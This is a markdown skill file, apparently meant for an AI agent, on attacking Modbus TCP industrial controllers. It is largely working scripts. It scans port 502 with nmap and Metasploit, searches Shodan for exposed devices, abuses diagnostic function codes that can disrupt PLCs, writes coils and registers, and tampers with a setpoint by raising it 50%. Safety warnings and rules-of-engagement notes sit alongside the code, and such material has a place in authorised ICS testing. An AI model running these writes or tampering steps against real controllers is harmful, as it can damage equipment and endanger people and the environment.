---
name: ics-modbus-tcp
description: "Modbus TCP attack skill — port 502 enumeration, coil/holding-register read/write, function-code abuse (FC8 diagnostic, FC43 MEI), write-with-no-confirm DoS, value tampering."
metadata:
  subdomain: ics-ot
  tags: [modbus, modbus-tcp, plc, scada, ics, ot, port-502]
  mitre_ics_attack: [T0801, T0802, T0855, T0836, T0831, T0843, T0861]
---

# Modbus TCP Attack

Modbus is the most widely deployed ICS protocol. TCP variant runs on **port 502**. No authentication. No encryption. No integrity checks. If you can reach port 502, you have full PLC control.

> **Safety Warning:** Writing to coils or registers on live PLCs can cause physical damage to equipment, environmental hazards, or safety incidents. ALWAYS confirm RoE explicitly authorizes Modbus write operations. Read-only reconnaissance is significantly lower risk.

## Common Ports
- **502/tcp** — Modbus TCP (standard)
- **502/udp** — Modbus UDP (rare)
- **5020/tcp** — Alternative Modbus port (some vendors)

## Discovery & Enumeration

```bash
# Nmap Modbus discovery
nmap -p 502 --open -sV --script=modbus-discover 10.0.0.0/24

# Nmap with detailed device info
nmap -p 502 --script=modbus-discover --script-args modbus-discover.aggressive=true 10.0.0.0/24

# Shodan/Censys (internet-facing — yes, they exist)
# shodan search "port:502 modbus"
# censys search "services.port=502"

# Metasploit scanner
msfconsole -q -x "use auxiliary/scanner/scada/modbusdetect; set RHOSTS 10.0.0.0/24; run; exit"
```

## Read Operations (Low Risk)

```python
# pymodbus — Read all data types
python3 -I -c '
from pymodbus.client import ModbusTcpClient
c = ModbusTcpClient("TARGET_IP", port=502)
c.connect()

# Read coils (digital outputs) — FC1
coils = c.read_coils(0, 100)
print("Coils 0-99:", coils.bits[:100])

# Read discrete inputs (digital inputs) — FC2
di = c.read_discrete_inputs(0, 100)
print("Discrete Inputs 0-99:", di.bits[:100])

# Read holding registers (read/write analog) — FC3
hr = c.read_holding_registers(0, 100)
print("Holding Registers 0-99:", hr.registers)

# Read input registers (read-only analog) — FC4
ir = c.read_input_registers(0, 100)
print("Input Registers 0-99:", ir.registers)

c.close()
'
```

## Function Code Abuse

```python
# FC8 — Diagnostic (can crash some PLCs)
python3 -I -c '
from pymodbus.client import ModbusTcpClient
from pymodbus.pdu import ModbusRequest
c = ModbusTcpClient("TARGET_IP", port=502)
c.connect()

# Sub-function 0x0000: Return Query Data (echo test)
result = c.execute(ModbusRequest(8, 0, [0x00, 0x00, 0xDE, 0xAD]))
print("Diagnostic result:", result)

# Sub-function 0x000A: Clear Counters (resets comm stats)
# Sub-function 0x0001: Restart Communications (can disrupt PLC)
c.close()
'

# FC43 — Read Device Identification (MEI)
python3 -I -c '
from pymodbus.client import ModbusTcpClient
from pymodbus.mei_message import ReadDeviceInformationRequest
c = ModbusTcpClient("TARGET_IP", port=502)
c.connect()

# Read basic device identification
req = ReadDeviceInformationRequest(read_code=0x01, unit=1)
result = c.execute(req)
if not result.isError():
    for obj_id, value in result.information.items():
        print(f"  Object {obj_id}: {value}")
c.close()
'
```

## Write Operations (HIGH RISK — RoE Required)

```python
# Write single coil — FC5 (turn output ON/OFF)
python3 -I -c '
from pymodbus.client import ModbusTcpClient
c = ModbusTcpClient("TARGET_IP", port=502)
c.connect()
# Write coil 0 = ON (0xFF00) or OFF (0x0000)
c.write_coil(0, True)   # Turn ON
c.write_coil(0, False)  # Turn OFF
c.close()
'

# Write single register — FC6
python3 -I -c '
from pymodbus.client import ModbusTcpClient
c = ModbusTcpClient("TARGET_IP", port=502)
c.connect()
# Write value 1234 to holding register 0
c.write_register(0, 1234)
c.close()
'

# Write multiple coils — FC15 / Write multiple registers — FC16
# Higher impact — can change multiple outputs simultaneously
```

## Value Tampering Attack

```python
# Read current setpoint, modify it, verify change
python3 -I -c '
from pymodbus.client import ModbusTcpClient
c = ModbusTcpClient("TARGET_IP", port=502)
c.connect()

# Read current temperature setpoint (example: register 40001 = index 0)
original = c.read_holding_registers(0, 1).registers[0]
print(f"Original setpoint: {original}")

# Write tampered value (e.g., increase by 50%)
tampered = int(original * 1.5)
c.write_register(0, tampered)

# Verify
new_val = c.read_holding_registers(0, 1).registers[0]
print(f"Tampered setpoint: {new_val}")

# RESTORE original value
c.write_register(0, original)
print(f"Restored to: {original}")
c.close()
'
```

## MITRE ICS ATT&CK Mapping
- **T0801** — Monitor Process State
- **T0802** — Automated Collection
- **T0855** — Unauthorized Command Message
- **T0836** — Modify Parameter
- **T0831** — Manipulation of Control
- **T0843** — Program Download (firmware update abuse)
- **T0861** — Point & Tag Identification
